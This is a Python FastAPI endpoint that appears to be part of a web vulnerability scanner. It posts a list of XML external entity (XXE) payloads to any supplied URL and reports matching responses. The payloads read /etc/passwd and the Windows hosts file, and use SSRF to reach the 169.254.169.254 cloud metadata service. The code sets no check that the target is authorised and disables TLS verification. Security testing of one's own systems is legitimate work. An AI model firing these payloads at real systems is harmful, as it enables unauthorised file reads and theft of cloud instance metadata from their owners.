from fastapi import APIRouter
from pydantic import BaseModel
import requests
import uuid

requests.packages.urllib3.disable_warnings()

router = APIRouter(tags=["XXE"])

XXE_PAYLOADS = [
    # Classic Linux file read
    (
        '<?xml version="1.0"?><!DOCTYPE foo [<!ELEMENT foo ANY>'
        '<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
        ["root:x:", "daemon:x:", "bin/bash"],
    ),
    # Windows path
    (
        '<?xml version="1.0"?><!DOCTYPE foo [<!ELEMENT foo ANY>'
        '<!ENTITY xxe SYSTEM "file:///c:/windows/system32/drivers/etc/hosts">]>'
        "<foo>&xxe;</foo>",
        ["localhost", "127.0.0.1"],
    ),
    # SSRF via XXE (internal metadata)
    (
        '<?xml version="1.0"?><!DOCTYPE foo [<!ELEMENT foo ANY>'
        '<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]>'
        "<foo>&xxe;</foo>",
        ["ami-id", "instance-id", "local-ipv4"],
    ),
    # Parameter entity (out-of-band)
    (
        '<?xml version="1.0"?><!DOCTYPE foo ['
        '<!ENTITY % xxe SYSTEM "file:///etc/passwd">'
        "%xxe;]><foo/>",
        ["root:x:", "daemon:x:"],
    ),
]

XXE_INDICATORS = ["root:x:", "daemon:x:", "bin/bash", "localhost", "127.0.0.1",
                  "ami-id", "instance-id"]


class XXERequest(BaseModel):
    url: str
    content_type: str = "application/xml"


@router.post("/xxe")
def xxe_scan(req: XXERequest):
    scan_id = str(uuid.uuid4())
    findings = []

    for i, (payload, indicators) in enumerate(XXE_PAYLOADS, start=1):
        try:
            r = requests.post(
                req.url,
                data=payload,
                headers={"Content-Type": req.content_type},
                timeout=10,
                verify=False,
            )
            hit = next((ind for ind in indicators if ind in r.text), None)
            if hit:
                findings.append({
                    "payload_index": i,
                    "payload_preview": payload[:80] + "...",
                    "indicator_matched": hit,
                    "response_snippet": r.text[:400],
                    "severity": "Critical",
                })
        except Exception:
            pass

    return {
        "scan_id": scan_id,
        "url": req.url,
        "vulnerable": len(findings) > 0,
        "findings": findings,
        "note": "XXE only triggers when the target parses XML input. "
                "Blind XXE needs an out-of-band callback to confirm.",
    }
